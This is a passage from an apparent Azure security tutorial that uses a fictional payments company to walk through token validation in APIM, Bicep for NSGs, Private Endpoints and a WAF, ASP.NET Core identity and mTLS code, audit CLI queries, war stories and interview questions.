The admin API (staff, workforce tenant) and internal service routes use the simpler policy. The list of allowed client application IDs stops a token made for another app in the tenant from working here.

```xml
<inbound>
  <base />
  <validate-azure-ad-token tenant-id="{{workforce-tenant-id}}"
      header-name="Authorization"
      failed-validation-httpcode="401"
      failed-validation-error-message="Unauthorized"
      output-token-variable-name="jwt">
    <client-application-ids>
      <application-id>{{ops-console-client-id}}</application-id>
    </client-application-ids>
    <audiences>
      <audience>api://vaultpay-payouts-admin</audience>
    </audiences>
    <required-claims>
      <claim name="roles" match="any">
        <value>Payouts.Limits.Write</value>
      </claim>
      <!-- Conditional Access auth context c1 = phishing-resistant MFA -->
      <claim name="acrs" match="any">
        <value>c1</value>
      </claim>
    </required-claims>
  </validate-azure-ad-token>
</inbound>
```

> **Try this yourself:** In a test APIM instance, put this policy on an echo API (one that returns what you send). Get a token for a *different* API in the same tenant, for example with `az account get-access-token --resource api://some-other-app`. Call the echo API with it. You should get `401`. Then remove the `audiences` block and try again. Seeing it succeed is the fastest way to remember why the audience matters.

### Bicep: spoke subnet, NSG and a Private Endpoint for Azure SQL

This module creates:

- the data subnet, with NSG rules enforced on Private Endpoints;
- a deny-by-default NSG;
- an Entra-only SQL server with public access turned off;
- the Private Endpoint with its DNS zone group.

The private DNS zone is in the connectivity subscription and is passed in by ID. The API versions are ones known to work at the time of writing; check the docs for current ones.

```bicep
@description('Name prefix, for example pay-prod')
param prefix string
param location string = resourceGroup().location
param vnetName string
param dataSubnetPrefix string = '10.20.3.0/27'
param appIntegrationSubnetPrefix string = '10.20.2.0/26'
@description('Resource ID of privatelink.database.windows.net in the hub')
param sqlPrivateDnsZoneId string
@description('Entra group that administers the SQL server')
param sqlAdminGroupName string
param sqlAdminGroupObjectId string

resource vnet 'Microsoft.Network/virtualNetworks@2024-05-01' existing = {
  name: vnetName
}

resource nsgData 'Microsoft.Network/networkSecurityGroups@2024-05-01' = {
  name: 'nsg-${prefix}-data'
  location: location
  properties: {
    securityRules: [
      {
        name: 'Allow-App-To-Sql'
        properties: {
          priority: 100
          direction: 'Inbound'
          access: 'Allow'
          protocol: 'Tcp'
          sourceAddressPrefix: appIntegrationSubnetPrefix   // App Service: rules by subnet, not ASG
          sourcePortRange: '*'
          destinationAddressPrefix: dataSubnetPrefix
          destinationPortRange: '1433'
        }
      }
      {
        name: 'Deny-All-Inbound'                            // sits above the default AllowVnetInBound
        properties: {
          priority: 4000
          direction: 'Inbound'
          access: 'Deny'
          protocol: '*'
          sourceAddressPrefix: '*'
          sourcePortRange: '*'
          destinationAddressPrefix: '*'
          destinationPortRange: '*'
        }
      }
    ]
  }
}

resource dataSubnet 'Microsoft.Network/virtualNetworks/subnets@2024-05-01' = {
  parent: vnet
  name: 'snet-data'
  properties: {
    addressPrefix: dataSubnetPrefix
    networkSecurityGroup: { id: nsgData.id }
    privateEndpointNetworkPolicies: 'NetworkSecurityGroupEnabled'  // otherwise the NSG is ignored for PEs
    defaultOutboundAccess: false                                    // private subnet
  }
}

resource sql 'Microsoft.Sql/servers@2023-08-01' = {
  name: 'sql-${prefix}'
  location: location
  identity: { type: 'SystemAssigned' }
  properties: {
    publicNetworkAccess: 'Disabled'
    minimalTlsVersion: '1.2'
    administrators: {
      administratorType: 'ActiveDirectory'
      azureADOnlyAuthentication: true      // no SQL logins, no passwords
      principalType: 'Group'
      login: sqlAdminGroupName
      sid: sqlAdminGroupObjectId
      tenantId: subscription().tenantId
    }
  }
}

resource peSql 'Microsoft.Network/privateEndpoints@2024-05-01' = {
  name: 'pe-${prefix}-sql'
  location: location
  properties: {
    subnet: { id: dataSubnet.id }
    privateLinkServiceConnections: [
      {
        name: 'sql'
        properties: {
          privateLinkServiceId: sql.id
          groupIds: [ 'sqlServer' ]
        }
      }
    ]
  }
}

resource peSqlDns 'Microsoft.Network/privateEndpoints/privateDnsZoneGroups@2024-05-01' = {
  parent: peSql
  name: 'default'
  properties: {
    privateDnsZoneConfigs: [
      {
        name: 'privatelink-database'
        properties: { privateDnsZoneId: sqlPrivateDnsZoneId }
      }
    ]
  }
}

output sqlFqdn string = sql.properties.fullyQualifiedDomainName
```

> **Watch out!** If you set `publicNetworkAccess: 'Disabled'` before the Private Endpoint and DNS work, every app breaks at once. Deploy the Private Endpoint first. Prove that the app's subnet resolves the name to the private IP. *Only then* turn public access off. Amit learned this in month 3, week 2, at 16:55 on a Friday. That is why the rollout timeline says "week 2" for Private Endpoints and "week 1" only for the servers nobody used.

### Bicep: Front Door WAF policy on DRS 2.2 with a payouts rate rule

Custom rules run before managed rules. This one limits payout calls per client IP at the edge, as a rough first layer. APIM's limit per user is the exact one. The `groupBy` format for grouping rate limits differs by API version, so it is left out here; check the docs.

```bicep
param wafName string
@allowed([ 'Detection', 'Prevention' ])
param mode string = 'Prevention'

resource waf 'Microsoft.Network/FrontDoorWebApplicationFirewallPolicies@2024-02-01' = {
  name: wafName
  location: 'Global'
  sku: { name: 'Premium_AzureFrontDoor' }
  properties: {
    policySettings: {
      enabledState: 'Enabled'
      mode: mode
      requestBodyCheck: 'Enabled'
      customBlockResponseStatusCode: 403
    }
    customRules: {
      rules: [
        {
          name: 'RateLimitPayouts'
          priority: 100
          enabledState: 'Enabled'
          ruleType: 'RateLimitRule'
          rateLimitDurationInMinutes: 1
          rateLimitThreshold: 60
          matchConditions: [
            {
              matchVariable: 'RequestUri'
              operator: 'Contains'
              negateCondition: false
              matchValue: [ '/api/payouts' ]
              transforms: [ 'Lowercase' ]
            }
          ]
          action: 'Block'
        }
        {
          name: 'BlockInternalHeaders'
          priority: 110
          enabledState: 'Enabled'
          ruleType: 'MatchRule'
          matchConditions: [
            {
              matchVariable: 'RequestHeader'
              selector: 'X-Internal-Caller'
              operator: 'Any'
              negateCondition: false
              matchValue: []
            }
          ]
          action: 'Block'
        }
      ]
    }
    managedRules: {
      managedRuleSets: [
        {
          ruleSetType: 'Microsoft_DefaultRuleSet'
          ruleSetVersion: '2.2'
          ruleSetAction: 'Block'
          exclusions: []            // narrow, reviewed exclusions only, each with a ticket
        }
        {
          ruleSetType: 'Microsoft_BotManagerRuleSet'
          ruleSetVersion: '1.1'     // check the current bot rule set version
        }
      ]
    }
  }
}
```

> **Boundary check:** this limit per IP is rough on purpose. Behind a busy office or mobile network, one IP means many merchants. So the limit is high, and the per-user limit is in APIM. It slows a simple flood. It does not identify anyone.

### ASP.NET Core: the Ledger API checks the service's role

This is the receiving side of calls between services. `Microsoft.Identity.Web` 4.x checks issuer, signature, lifetime and audience. The policy checks the role.

```json
{
  "AzureAd": {
    "Instance": "https://login.microsoftonline.com/",
    "TenantId": "<workforce-tenant-id>",
    "ClientId": "<ledger-api-client-id>",
    "Audience": "api://vaultpay-ledger"
  }
}
```

```csharp
using Microsoft.Identity.Web;

var builder = WebApplication.CreateBuilder(args);

builder.Services.AddAuthentication()
    .AddMicrosoftIdentityWebApi(builder.Configuration.GetSection("AzureAd"));

builder.Services.AddAuthorizationBuilder()
    .AddPolicy("CanReserve", p => p
        .RequireAuthenticatedUser()
        .RequireRole("Ledger.Reserve")                 // app role in the token's roles claim
        .RequireClaim("idtyp", "app"));                // app-only token, not a user token

var app = builder.Build();
app.UseAuthentication();
app.UseAuthorization();

app.MapPost("/reservations", (ReservationRequest req) => Results.Created($"/reservations/{Guid.NewGuid()}", null))
   .RequireAuthorization("CanReserve");

app.Run();

record ReservationRequest(string MerchantId, decimal Amount, string Currency);
```

The `idtyp` claim appears in app-only tokens only if the API's app registration asks for it as an optional claim. If you do not set it up, check that `scp` is missing instead. Shape only: check the docs.

### ASP.NET Core: the Payouts API calls the Ledger API with its managed identity

```csharp
using Azure.Core;
using Azure.Identity;

var builder = WebApplication.CreateBuilder(args);

// In production, name the identity explicitly. DefaultAzureCredential is for local dev.
TokenCredential credential = builder.Environment.IsDevelopment()
    ? new DefaultAzureCredential()
    : new ManagedIdentityCredential(
        ManagedIdentityId.FromUserAssignedClientId(builder.Configuration["PayoutsIdentityClientId"]!));

builder.Services.AddSingleton(credential);
builder.Services.AddTransient<LedgerTokenHandler>();
builder.Services.AddHttpClient("ledger", c => c.BaseAddress = new Uri(builder.Configuration["LedgerBaseUrl"]!))
    .AddHttpMessageHandler<LedgerTokenHandler>();

var app = builder.Build();
app.Run();

sealed class LedgerTokenHandler(TokenCredential credential) : DelegatingHandler
{
    private static readonly TokenRequestContext Ctx = new(["api://vaultpay-ledger/.default"]);

    protected override async Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken ct)
    {
        // Azure.Identity caches tokens; this does not call Entra on every request.
        AccessToken token = await credential.GetTokenAsync(Ctx, ct);
        request.Headers.Authorization = new("Bearer", token.Token);
        return await base.SendAsync(request, ct);
    }
}
```

`ManagedIdentityId` is in recent `Azure.Identity` versions. Older versions take the client ID as a text value in the constructor. Check your package version.

### ASP.NET Core: an mTLS sketch for the partner webhook

VaultPay's payout partner calls a webhook with status updates. The endpoint:

- requires a client certificate that leads back to the partner's CA;
- matches the certificate to a known partner;
- *still* checks the signature on the content (covered in [Chapter 6](#sec-threat-modeling)).

This sketch runs on Kestrel (the .NET web server) directly, for example in a container. For App Service, see the note after it.

> **Watch out!** Front Door ends TLS at the edge, so a client certificate never reaches your origin through it. For partner mTLS, end TLS on something that checks client certificates. That can be Application Gateway v2's **mutual authentication**, which checks the chain against a trusted client CA and can pass certificate details to the backend in a header. Or it can be the app itself behind a Layer 4 (network level) path. Check the current Front Door docs before you assume something else. VaultPay sends partner webhooks to a small Application Gateway with WAF and mutual authentication. It keeps Front Door for merchants.

```csharp
using System.Security.Claims;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;
using Microsoft.AspNetCore.Authentication.Certificate;
using Microsoft.AspNetCore.Server.Kestrel.Https;

var builder = WebApplication.CreateBuilder(args);

builder.WebHost.ConfigureKestrel(k => k.ConfigureHttpsDefaults(https =>
{
    https.ClientCertificateMode = ClientCertificateMode.RequireCertificate;
}));

// The partner's issuing CA, shipped with the app or loaded from Key Vault at start-up (.NET 9+ loader)
var partnerRoot = X509CertificateLoader.LoadCertificateFromFile("certs/payout-partner-root.cer");

builder.Services.AddSingleton<IPartnerRegistry, PartnerRegistry>();

builder.Services.AddAuthentication(CertificateAuthenticationDefaults.AuthenticationScheme)
    .AddCertificate(o =>
    {
        o.AllowedCertificateTypes = CertificateTypes.Chained;
        o.ChainTrustValidationMode = X509ChainTrustMode.CustomRootTrust;  // trust only the partner CA
        o.CustomTrustStore = new X509Certificate2Collection { partnerRoot };
        o.RevocationMode = X509RevocationMode.Online;
        o.ValidateCertificateUse = true;        // EKU must include client authentication
        o.ValidateValidityPeriod = true;
        o.Events = new CertificateAuthenticationEvents
        {
            OnCertificateValidated = ctx =>
            {
                var registry = ctx.HttpContext.RequestServices.GetRequiredService<IPartnerRegistry>();
                var thumb = ctx.ClientCertificate.GetCertHashString(HashAlgorithmName.SHA256);
                var partner = registry.FindByThumbprint(thumb);   // pinned list, rotated with the partner
                if (partner is null)
                {
                    ctx.Fail("Unknown client certificate");
                    return Task.CompletedTask;
                }
                ctx.Principal = new ClaimsPrincipal(new ClaimsIdentity(
                [
                    new Claim("partner_id", partner.Id),
                    new Claim(ClaimTypes.Role, "Webhook.Deliver")
                ], ctx.Scheme.Name));
                ctx.Success();
                return Task.CompletedTask;
            }
        };
    });

builder.Services.AddAuthorization();
var app = builder.Build();
app.UseAuthentication();
app.UseAuthorization();

app.MapPost("/webhooks/payout-status", (HttpContext http) =>
{
    // Next: verify the HMAC signature and timestamp, then re-fetch status from the partner API.
    return Results.Accepted();
}).RequireAuthorization(p => p.RequireRole("Webhook.Deliver"));

app.Run();

public interface IPartnerRegistry { Partner? FindByThumbprint(string sha256Thumbprint); }
public sealed record Partner(string Id);
public sealed class PartnerRegistry : IPartnerRegistry
{
    // Load pinned thumbprints from configuration; keep the current and next cert during rotation.
    public Partner? FindByThumbprint(string t) => null;
}
```

**On App Service**, the platform ends TLS. Turn on client certificates for the app (`clientCertEnabled: true`, `clientCertMode: 'Required'`). Then add `builder.Services.AddCertificateForwarding(o => o.CertificateHeader = "X-ARR-ClientCert")`, and `app.UseCertificateForwarding()` before authentication. Do this only if the app can be reached *only* through the App Service front end. Otherwise anyone can send that header.

The outgoing side (the adapter that shows VaultPay's certificate to the partner) loads the certificate from Key Vault with the service's managed identity. It attaches it to a `SocketsHttpHandler`:

```csharp
using Azure.Security.KeyVault.Certificates;

var certClient = new CertificateClient(new Uri(builder.Configuration["KeyVaultUri"]!), credential);
X509Certificate2 clientCert = (await certClient.DownloadCertificateAsync("payout-partner-mtls")).Value;

builder.Services.AddHttpClient("partner")
    .ConfigurePrimaryHttpMessageHandler(() => new SocketsHttpHandler
    {
        SslOptions = { ClientCertificates = new X509CertificateCollection { clientCert } },
        PooledConnectionLifetime = TimeSpan.FromMinutes(15)   // pick up rotated certs
    });
```

The managed identity needs **Key Vault Secrets User** on the vault, because downloading a certificate with its private key reads the backing secret. The vault needs **Key Vault Certificates Officer** only for whoever renews it. Check the docs for the exact roles for your rotation flow.

### az CLI: find and close the gaps

```bash
# 1. Every resource with public network access still enabled
az graph query -q "resources
  | where properties.publicNetworkAccess =~ 'Enabled'
  | project name, type, resourceGroup, subscriptionId" -o table

# 2. SQL firewall rules, including the 0.0.0.0 'Allow Azure services' rule
az sql server firewall-rule list -g rg-pay-prod -s sql-pay-prod -o table

# 3. Close the public endpoint once the Private Endpoint and DNS are proven
az sql server update -g rg-pay-prod -n sql-pay-prod --enable-public-network false

# 4. Check an App Service's access restrictions for AzureCloud or 0.0.0.0/0
az webapp config access-restriction show -g rg-pay-prod -n app-payouts-admin

# 5. Prove DNS resolves privately from inside the spoke (run from a Bastion-reached VM)
nslookup sql-pay-prod.database.windows.net

# 6. Find permanent Owner assignments that should be PIM-eligible instead
az role assignment list --all --role Owner \
  --query "[].{who:principalName, type:principalType, scope:scope}" -o table

# 7. NSG rules that allow SSH or RDP from anywhere
az graph query -q "resources
  | where type =~ 'microsoft.network/networksecuritygroups'
  | mv-expand r = properties.securityRules
  | where r.properties.access =~ 'Allow' and r.properties.direction =~ 'Inbound'
  | where r.properties.sourceAddressPrefix in ('*', 'Internet', '0.0.0.0/0')
  | where r.properties.destinationPortRange in ('22', '3389', '*')
  | project nsg = name, rule = r.name, resourceGroup" -o table
```

Turn the first and last queries into Azure Policy assignments with **deny** effects, so the gap cannot open again. Most PaaS services have built-in "public network access should be disabled" definitions. How this works is in [Azure Infrastructure Chapter 2](#az-governance-policy).

**Edge cases and exceptions:**

- **Query 1 misses resources where the property is empty.** Some resource types leave `publicNetworkAccess` unset, which often means on. Add `or isnull(properties.publicNetworkAccess)` and check each type's default.
- **Query 7 misses port ranges and lists.** A rule that allows `3000-4000`, or uses `destinationPortRanges`, gets past an exact match. Treat the query as a first pass, and let Defender for Cloud's recommendations catch the rest.

> **Mini-challenge:** VaultPay's reporting service runs in the data spoke and reads from a read replica in the payments spoke. Someone suggests allowing the whole data spoke address range (CIDR) to reach the payments spoke on 1433 "because it is simpler". What do you suggest instead, and which two controls make it safe?
>
> <details><summary>Answer</summary>
>
> Give the reporting service its own managed identity with a read-only database role on the replica only. Allow only the reporting service's integration subnet (not the whole spoke) to reach the replica's Private Endpoint on 1433, through the hub firewall with a logged network rule.
>
> The two controls:
>
> - **Identity:** Entra-only auth with a least-privilege role, so even a reachable database refuses other identities.
> - **Segmentation:** a narrow network rule, so other services in the data spoke cannot even try to connect.
>
> Better still, publish a reporting copy of the data to the data spoke, so it never touches the payments database at all.
>
> </details>

### Security checklist

"Can I tick the first point?" asks Amit. "The databases are all closed."

"Today," says Rekha. "Show me the policy that keeps the next one closed."

- [ ] No PaaS data store has public network access enabled; Azure Policy denies it.
- [ ] "Allow Azure services and resources to access this server" is off on every SQL server.
- [ ] No NSG or access restriction uses `AzureCloud` or `0.0.0.0/0` as an allowed source for management or data ports.
- [ ] Every origin is reachable only through Front Door: Private Link origin, or service tag plus FDID check.
- [ ] Front Door WAF is in Prevention mode on DRS 2.2, with every exclusion ticketed.
- [ ] Public IPs outside Front Door have DDoS Network or IP Protection, or there is a written decision not to.
- [ ] APIM checks issuer, audience, signature, lifetime and scope or role on every API, and removes trust headers sent by clients.
- [ ] Each service checks tokens again in code and checks object-level access.
- [ ] Service-to-service calls use managed identity tokens with app roles and assignment required.
- [ ] mTLS is used at partner boundaries and webhook receivers, with certificate rotation tested.
- [ ] Every Private Endpoint name resolves to a private IP from every consuming subnet.
- [ ] Private Endpoint subnets have network policies enabled where NSGs must apply.
- [ ] All outgoing traffic from every spoke goes through Azure Firewall with an FQDN allow list. Denies are logged and reviewed.
- [ ] No standing Owner, Contributor or User Access Administrator; PIM with MFA and justification.
- [ ] No public management ports; Bastion for VM access.
- [ ] WAF, firewall, APIM and Entra sign-in logs go to Microsoft Sentinel, kept at least as long as the audit requires.

## War stories

An old address, a guard who was too strict, and an expensive idea that nobody needed.

### The Private Endpoint that resolved publicly

In month 3, week 2, Amit adds a Private Endpoint for the Key Vault and turns off its public access. Ten minutes later, every service in the payments spoke fails to start. The error says: "Public network access is disabled and request is not from a trusted service nor via an approved private link."

The Private Endpoint was fine. The **private DNS zone** `privatelink.vaultcore.azure.net` had been created in the payments subscription and linked to the payments VNet. But the payments VNet used custom DNS servers in the hub (to look up on-premises names).

Those servers sent Azure names to a public resolver, not to Azure DNS through the DNS Private Resolver. So the name resolved to the public address. The connection went to the public endpoint, and the vault refused it, exactly as set up.

Amit turned public access back on to stop the outage. That was the right choice at 16:55 on a Friday. On Monday, the zone moved to the connectivity subscription and was linked to the hub.

The hub's DNS sent `privatelink.*` zones through the DNS Private Resolver. VaultPay wrote the lesson into its runbook. **Prove the name resolves from the calling subnet before you turn off public access.** The full story of why this happens is in [Azure Infrastructure Chapter 4](#az-private-endpoints-dns).

### The WAF that blocked the payouts it was meant to protect

In month 3, week 3, the Front Door WAF moves from Detection to Prevention on DRS 2.2. Within an hour, Pooja's mobile team reports that payout requests from Android fail with 403. The WAF log shows an SQL injection rule matching the `reference` field in the JSON body. Merchants were typing payment references like `INV-0042 OR 0043`.

The easy fix is to turn the rule off. The right fix is a **narrow exclusion**. Exclude the JSON body field `reference` from that one rule, on that one path, with a ticket that names Anjali as owner. (An exclusion belongs to a rule, not to a path. So this path gets its own WAF policy. Check the current docs.)

The Payouts API already uses parameterised queries (input is kept apart from the SQL), so the field was never open to injection. The WAF was the second line of defence, not the first. VaultPay also changed how it rolls out rules.

Run Prevention mode for one route at a time, starting with the least important, and review a week of Detection logs first.

> **War story:** A team in another company "fixed" a similar false alarm by switching the whole policy back to Detection "for a few days". It stayed there for fourteen months, until a penetration tester noticed. A switch back needs an end date, just like a risk exception.

### The service mesh that wasn't needed

In month 4, a well-meant proposal arrives. It says to put all 20 services on a service mesh to get mTLS between them, "because Zero Trust requires mTLS". You ask one question: what attack does it stop that managed identity tokens with app roles do not?

The honest answer is "an attacker on the network reading traffic between services". That is already handled. Every call is TLS to a Private Endpoint, and the network is segmented. The mesh would add a control plane, sidecars, certificate rotation and a new way to fail.

VaultPay spent the time on egress control and PIM instead, which closed two real findings. The mesh talk will return when the platform moves to containers at large scale, for traffic management and monitoring. That is the right time to have it.

## Interview corner

Practise explaining which layer stops which attack. Then compare with the model answer.

**Q1. What is Zero Trust, in one sentence, and what are its three principles?**

Never give trust because of network location. Authenticate and authorise every request using all available signals. The three principles:

- verify explicitly (identity, device, location and risk on every request);
- use least-privilege access (only when needed and only what is needed);
- assume breach (segment, encrypt, monitor, keep the blast radius small).

A strong answer adds that network controls do not disappear. They become one layer instead of the source of trust.

**Q2. Your APIM gateway validates JWTs. Why should the backend API validate them again?**

Because the gateway is a filter, not a guarantee. Routes get added without policies. APIs get reached by other paths (a Private Endpoint, a wrongly set origin, another internal caller). And the gateway cannot know object-level rules like "this merchant owns this payout".

The service checks the token (issuer, audience, signature, lifetime) and then does the authorisation that only it can do. Defence in depth means each layer is correct on its own.

**Q3. When would you choose mTLS over managed identity for service-to-service authentication?**

Choose mTLS:

- when the other side is not in your Entra trust area and cannot use workload identity federation (a bank or payment partner);
- when a standard or contract requires certificate sign-in or certificate-bound tokens (RFC 8705, FAPI-style profiles);
- when the client cannot run an OAuth flow;
- for incoming webhooks from partners.

Inside your own Azure system, use managed identity tokens with app roles. They give stronger and richer proof: audience, role, short lifetime and credentials rotated by the platform. They also cost much less to run. mTLS everywhere is usually too much.

**Q4. A Private Endpoint is configured, but the app still connects to the public IP. What's wrong, and how do you prove it?**

DNS. There are two likely causes. The private DNS zone is not linked to the VNet the app resolves from. Or a custom DNS server does not forward the `privatelink` zone to Azure DNS (directly or through a DNS Private Resolver).

Prove it by resolving the resource's normal FQDN from the app's subnet (from a VM there, or the App Service console). Check whether you get the private IP. Fix DNS before you turn off public access. Never "fix" it by turning public access back on for good.

**Q5. Front Door sits in front of your App Service with a WAF. A penetration tester still reaches the App Service directly. How do you close it, and what's the trap?**

Best: use a Front Door Premium Private Link origin and turn off the App Service's public access, so there is no public path. Otherwise: limit access to the `AzureFrontDoor.Backend` service tag **and** check that the `X-Azure-FDID` header equals your profile's ID.

The trap is using the service tag alone. It covers every Front Door profile in Azure, so an attacker can make their own profile and point it at your origin.

## Check your understanding

1. Why isn't the `AzureFrontDoor.Backend` service tag enough to lock an origin?

<details><summary>Answer</summary>

It covers every Front Door profile in Azure, including one an attacker creates. Add the `X-Azure-FDID` check, or better, use a Private Link origin with no public endpoint.

</details>

2. APIM validates the token. Why does the Payouts API validate it again?

<details><summary>Answer</summary>

Because APIM is a filter, not a guarantee. A route without the policy, a private path or a second gateway would get round it. Also, only the service can check that the merchant owns the account.

</details>

3. What happens if you disable public access on Key Vault before the private DNS zone resolves from the app's subnet?

<details><summary>Answer</summary>

The name resolves to the public IP. The connection hits a disabled public endpoint, and every service that needs the vault fails. Prove private resolution first.

</details>

4. For calls between two of VaultPay's own services in Azure, would you choose mTLS or managed identity tokens?

<details><summary>Answer</summary>

Managed identity tokens with app roles and exact audiences. They prove the workload and its permissions, rotate automatically, and need no certificates to manage. Keep mTLS for partners outside the tenant.

</details>

5. The firewall allows `*.blob.core.windows.net` from the merchant spoke. What's the risk?

<details><summary>Answer</summary>

A taken-over service can copy data to any storage account in Azure, including an attacker's. Allow only the exact account names you use.

</details>

6. Which Zero Trust principle does PIM mainly serve, and what does it not stop?

<details><summary>Answer</summary>

Least privilege: the extra rights exist only when activated, for a short time. It does not stop a phished admin from misusing a role during an activation. So use it with phishing-resistant MFA and alerts.

</details>

## Key takeaways

- **An IP address is a filter, not an identity.** Every request carries a token you check. Network rules limit the blast radius.
- **Verify explicitly, use least privilege, assume breach.** Each principle answers a different attacker move: spoofing, elevation and lateral movement.
- **Each layer does one job.** Front Door absorbs and filters. APIM rejects callers with no sign-in and abusive calls. The service checks access to objects. The network segments and controls egress. PIM controls people.
- **Private Endpoints are a DNS project.** Prove the name resolves privately from the calling subnet before you turn off public access.
- **Lock the origin to your Front Door.** Private Link origin, or the service tag plus the FDID header; never the tag alone.
- **Fix the audience everywhere.** In APIM and in code. A token for another API must fail.
- **Inside, use managed identity tokens with app roles. At partner boundaries, use mTLS.** mTLS everywhere costs a lot and gives little back.
- **Egress control turns an SSRF bug from a data breach into a line in a log.**
- **No permanent admin.** PIM, phishing-resistant MFA and Bastion close the doors that attackers use most.

## Next steps

- [Chapter 6 · Practical threat modelling with STRIDE](#sec-threat-modeling)
- [Chapter 4 · Eliminating secrets: managed identities, workload identity and Key Vault](#sec-managed-identity)

## Sources

- NIST SP 800-207, *Zero Trust Architecture* (August 2020): https://csrc.nist.gov/pubs/sp/800/207/final
- CISA, *Zero Trust Maturity Model* version 2.0: https://www.cisa.gov/zero-trust-maturity-model
- Microsoft Learn, Zero Trust guidance centre: https://learn.microsoft.com/security/zero-trust/
- Microsoft Learn, What is a private endpoint?: https://learn.microsoft.com/azure/private-link/private-endpoint-overview
- Microsoft Learn, Manage network policies for private endpoints: https://learn.microsoft.com/azure/private-link/disable-private-endpoint-network-policy
- Microsoft Learn, Azure Private Endpoint DNS configuration: https://learn.microsoft.com/azure/private-link/private-endpoint-dns
- Microsoft Learn, API Management `validate-jwt` policy: https://learn.microsoft.com/azure/api-management/validate-jwt-policy
- Microsoft Learn, API Management `validate-azure-ad-token` policy: https://learn.microsoft.com/azure/api-management/validate-azure-ad-token-policy
- Microsoft Learn, API Management `rate-limit-by-key` policy: https://learn.microsoft.com/azure/api-management/rate-limit-by-key-policy
- Microsoft Learn, Azure WAF DRS rule sets and support policy: https://learn.microsoft.com/azure/web-application-firewall/ruleset-support-policy
- Microsoft Learn, Secure traffic to Azure Front Door origins: https://learn.microsoft.com/azure/frontdoor/origin-security
- Microsoft Learn, Azure DDoS Protection overview: https://learn.microsoft.com/azure/ddos-protection/ddos-protection-overview
- Microsoft Learn, Choose the right Azure Firewall SKU: https://learn.microsoft.com/azure/firewall/choose-firewall-sku
- Microsoft Learn, Default outbound access in Azure: https://learn.microsoft.com/azure/virtual-network/ip-services/default-outbound-access
- Microsoft Learn, What is Microsoft Entra Privileged Identity Management?: https://learn.microsoft.com/entra/id-governance/privileged-identity-management/pim-configure
- Microsoft Learn, Configure certificate authentication in ASP.NET Core: https://learn.microsoft.com/aspnet/core/security/authentication/certauth
- Microsoft Learn, Managed identities for App Service: https://learn.microsoft.com/azure/app-service/overview-managed-identity
- RFC 8705, OAuth 2.0 Mutual-TLS Client Authentication and Certificate-Bound Access Tokens: https://datatracker.ietf.org/doc/html/rfc8705
- RFC 9449, OAuth 2.0 Demonstrating Proof of Possession (DPoP): https://datatracker.ietf.org/doc/html/rfc9449
- RFC 9700, Best Current Practice for OAuth 2.0 Security: https://datatracker.ietf.org/doc/html/rfc9700
- RFC 8446, The Transport Layer Security (TLS) Protocol Version 1.3: https://datatracker.ietf.org/doc/html/rfc8446
- OWASP API Security Top 10 2023: https://owasp.org/API-Security/editions/2023/en/0x11-t10/
- MITRE ATT&CK, T1190 Exploit Public-Facing Application, T1021 Remote Services, T1078 Valid Accounts: https://attack.mitre.org/
- PCI Security Standards Council, PCI DSS v4.0.1: https://www.pcisecuritystandards.org/
- Adam Shostack, *Threat Modeling: Designing for Security* (Wiley, 2014)
- Microsoft Learn, Azure encryption overview: https://learn.microsoft.com/azure/security/fundamentals/encryption-overview
